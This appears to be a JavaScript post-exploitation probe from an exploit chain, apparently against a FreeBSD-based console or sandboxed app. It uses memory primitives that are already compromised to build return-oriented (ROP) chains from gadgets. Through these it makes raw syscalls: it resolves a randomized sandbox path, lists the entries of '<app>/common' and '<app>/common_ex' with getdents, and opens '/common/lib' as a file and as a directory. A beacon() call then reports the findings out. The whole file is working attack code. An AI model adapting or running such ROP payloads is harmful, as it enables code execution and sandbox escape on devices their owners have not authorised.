// probe202 — what is <app>/common/lib?  d_type of common/common_ex entries,
// and open(lib) as a file vs a directory.
//
//   round 0: randomized_path
//   round 1: list <app>/common    -> names + d_type
//   round 2: list <app>/common_ex -> names + d_type
//   round 3: open(<app>/common/lib, O_RDONLY)        -> r1
//            open(<app>/common/lib, O_DIRECTORY)     -> r2
//            open(<app>/common_ex/lib, O_RDONLY)     -> r3
//            open(<app>/common_ex/lib, O_DIRECTORY)  -> r4
const p202_SYS_OPEN = 5;
const p202_SYS_CLOSE = 6;
const p202_SYS_GETDENTS = 0x110;
const p202_SYS_RANDOMIZED_PATH = 0x25a;
const p202_O_RDONLY = 0;
const p202_O_DIRECTORY = 0x20000;

globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;

let p202_pbuf = 0;
let p202_lenptr = 0;
let p202_dbuf1 = 0;
let p202_dbuf2 = 0;
let p202_fd = 0;
let p202_count1 = 0;
let p202_count2 = 0;
let p202_r1 = 0;
let p202_r2 = 0;
let p202_r3 = 0;
let p202_r4 = 0;

function p202_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p202_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p202_qword(text, index) {
  let v = 0n;
  for (let j = 0; j < 8; j++) {
    const c = index + j < text.length ? text.charCodeAt(index + j) : 0;
    v |= BigInt(c) << BigInt(8 * j);
  }
  return v;
}

function p202_write_string_raw(T, addr, text) {
  const words = [];
  for (let i = 0; i < text.length; i += 8) {
    words.push(T.pop_rax, p202_qword(text, i), T.pop_rdi, addr + i, T.store_rax);
  }
  return { raw: words, tag: 'path' };
}

function p202_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p202_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p202_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p202_open(T, flags, ret_slot, tag) {
  const raw = p202_call(T, p202_SYS_OPEN, [p202_pbuf, flags]);
  raw.push(T.pop_rdi, p202_fd, T.store_rax);
  raw.push(T.pop_rdi, ret_slot, T.store_rax);
  return { raw, tag };
}

function poc_prepare() {
  p202_pbuf = malloc(0x100);
  p202_lenptr = malloc(4);
  p202_dbuf1 = malloc(0x1000);
  p202_dbuf2 = malloc(0x1000);
  p202_fd = malloc(8);
  p202_count1 = malloc(8);
  p202_count2 = malloc(8);
  p202_r1 = malloc(8);
  p202_r2 = malloc(8);
  p202_r3 = malloc(8);
  p202_r4 = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(p202_pbuf + i, 0);
  write32(p202_lenptr, 0);
  for (let i = 0; i < 0x1000; i++) {
    write8(p202_dbuf1 + i, 0);
    write8(p202_dbuf2 + i, 0);
  }
  for (const slot of [p202_fd, p202_count1, p202_count2, p202_r1, p202_r2, p202_r3, p202_r4]) write64(slot, 0);

  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p202_SYS_RANDOMIZED_PATH, address: T.syscall_wrapper, args: [0, p202_pbuf, p202_lenptr], tag: 'randomized_path' },
    ];
  }

  if (round === 1 || round === 2) {
    const suffix = round === 1 ? '/common' : '/common_ex';
    const dbuf = round === 1 ? p202_dbuf1 : p202_dbuf2;
    const count = round === 1 ? p202_count1 : p202_count2;
    return [
      p202_write_string_raw(T, p202_pbuf + 10, suffix),
      p202_open(T, p202_O_RDONLY | p202_O_DIRECTORY, p202_fd, 'open_dir'),
      { raw: p202_fd_call(T, p202_SYS_GETDENTS, [T.pop_rsi, dbuf, T.pop_rdx, 0x1000]), tag: 'getdents' },
      { raw: [T.pop_rdi, count, T.store_rax], tag: 'save_count' },
      { raw: p202_fd_call(T, p202_SYS_CLOSE, []), tag: 'close_dir' },
    ];
  }

  return [
    p202_write_string_raw(T, p202_pbuf + 10, '/common/lib'),
    p202_open(T, p202_O_RDONLY, p202_r1, 'open_lib_file'),
    p202_open(T, p202_O_RDONLY | p202_O_DIRECTORY, p202_r2, 'open_lib_dir'),
    { raw: p202_fd_call(T, p202_SYS_CLOSE, []), tag: 'close_lib' },
    p202_write_string_raw(T, p202_pbuf + 10, '/common_ex/lib'),
    p202_open(T, p202_O_RDONLY, p202_r3, 'open_lib2_file'),
    p202_open(T, p202_O_RDONLY | p202_O_DIRECTORY, p202_r4, 'open_lib2_dir'),
    { raw: p202_fd_call(T, p202_SYS_CLOSE, []), tag: 'close_lib2' },
  ];
}

function p202_parse(dbuf, count) {
  const base = native_context.stage.backing;
  let off = 0;
  let out = '';
  let guard = 0;
  while (off + 8 <= count && guard < 64) {
    const reclen = stage_view.getUint16(dbuf - base + off + 4, true);
    const dtype = stage_view.getUint8(dbuf - base + off + 6);
    const namlen = stage_view.getUint8(dbuf - base + off + 7);
    let name = '';
    for (let i = 0; i < namlen && i < 64; i++) {
      const c = stage_view.getUint8(dbuf - base + off + 8 + i);
      name += c >= 32 && c < 127 ? String.fromCharCode(c) : '?';
    }
    out += name + ':' + dtype + ',';
    if (reclen <= 0) break;
    off += reclen;
    guard++;
  }
  return out;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 4;
}

function poc_finish() {
  const c1 = p202_u32(p202_count1);
  const c2 = p202_u32(p202_count2);
  beacon(
    'P202',
    `c1=${c1}|a=${p202_parse(p202_dbuf1, c1)}|c2=${c2}|b=${p202_parse(p202_dbuf2, c2)}|r1=0x${p202_u64(p202_r1).toString(16)}|r2=0x${p202_u64(p202_r2).toString(16)}|r3=0x${p202_u64(p202_r3).toString(16)}|r4=0x${p202_u64(p202_r4).toString(16)}`,
  );
}
